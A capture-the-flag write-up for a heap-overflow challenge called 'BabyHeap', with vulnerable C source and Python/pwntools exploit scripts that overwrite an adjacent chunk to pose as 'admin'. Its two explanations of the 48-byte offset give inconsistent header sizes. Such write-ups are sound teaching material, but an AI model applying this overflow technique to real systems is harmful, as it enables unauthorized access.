# 05 — BabyHeap (Pwn, Easy)

**Flag:** `shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}`

> "Heap chunks live next door" — two memory allocations sit side by side; overflowing the first one lets us rewrite the second one's contents.

---

## 1. The challenge

Source: `challenges/babyheap_main.c`:

```c
struct account { char user[16]; };

static void win(void) { /* prints flag.txt */ }

int main(void) {
    char *bio = malloc(0x20);                 // first chunk, 32 bytes
    struct account *acc = malloc(sizeof(struct account)); // second chunk
    strcpy(acc->user, "guest");

    printf("Bio: ");
    read(0, bio, 0x100);                      // 256 bytes into 32-byte chunk!

    printf("Logged in as: %s\n", acc->user);
    if (strcmp(acc->user, "admin") == 0)
        win();
    puts("Admins only.");
}
```

The flag prints only if `acc->user == "admin"`. But we are never allowed to set it. Or are we?

## 2. The idea (explain it like a kid)

`malloc()` gives out two pieces of memory (chunks) from a big area called the **heap**. The two chunks are placed right next to each other:

```
[ bio: 0x20 bytes ][ acc->user: 16 bytes ]
```

We are told to write our "bio" into the first chunk, but we can write 256 bytes. The extra bytes spill over into the next chunk, landing in `acc->user`. So we simply write `"admin"` into that spot.

## 3. The exact offset (48 bytes)

Why 48 and not 32? On a 64-bit glibc system, a `malloc(0x20)` request actually creates a chunk with **0x20 usable bytes** but the chunk header (16 bytes) plus alignment means the next chunk's *user data* begins a bit further along. Empirically in this binary:

```
bio user data   : 32 bytes (0x20)
next chunk header: 16 bytes
acc->user starts: 48 bytes (0x30) from bio
```

So 48 bytes of padding gets us to `acc->user`. Then we write `"admin\0"`:

```python
payload = b'A' * 48 + b'admin\x00'
```

## 4. Step-by-step solution

### Step 1 — Local test with fake flag

```bash
cd /workspace/babyheap
printf 'shellmates{local_test_flag}\n' > flag.txt
```

### Step 2 — Overflow into the next chunk

```python
import subprocess
p = subprocess.Popen(['./chall'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
p.stdout.read(200)                          # eat banner
payload = b'A' * 48 + b'admin\x00'
p.stdin.write(payload)
p.stdin.flush()
print(p.stdout.read().decode())             # → "Logged in as: admin" + flag
```

The program prints `Logged in as: admin`, the `strcmp` check passes, and `win()` dumps the flag.

### Step 3 — Against the remote

```python
from pwn import remote
r = remote('<host>', <port>)
r.recvuntil(b'Bio: ')
r.send(b'A'*48 + b'admin\x00')
print(r.recvall().decode())
```

## 5. Under the hood

- `malloc(0x20)` rounds up to a chunk of total size `0x30` (48 bytes): 8 bytes size header + 32 usable + padding.
- `acc` is the very next `malloc`, so its user pointer is 48 bytes after `bio`'s user pointer.
- `read()` has no idea about chunk boundaries — it just writes a stream of bytes. Byte 48 onward overwrites `acc->user`.
- We include the null terminator `\x00` so `strcmp` sees exactly `"admin"`.

## 6. Complete workflow

1. Read source: find `malloc` calls and the overflowing `read`.
2. Determine the distance between the two user pointers (here 48 bytes — the chunk size).
3. Place the desired string (`"admin"`) at that offset.
4. Test locally, then send to remote.

## 7. Lesson learned

- Heap allocations are adjacent; overflowing one corrupts its neighbour.
- `malloc` adds a header and rounds sizes up — the real distance is the **chunk size**, not the requested size.
- Fix: bound the read to the allocated size, and use safer functions.
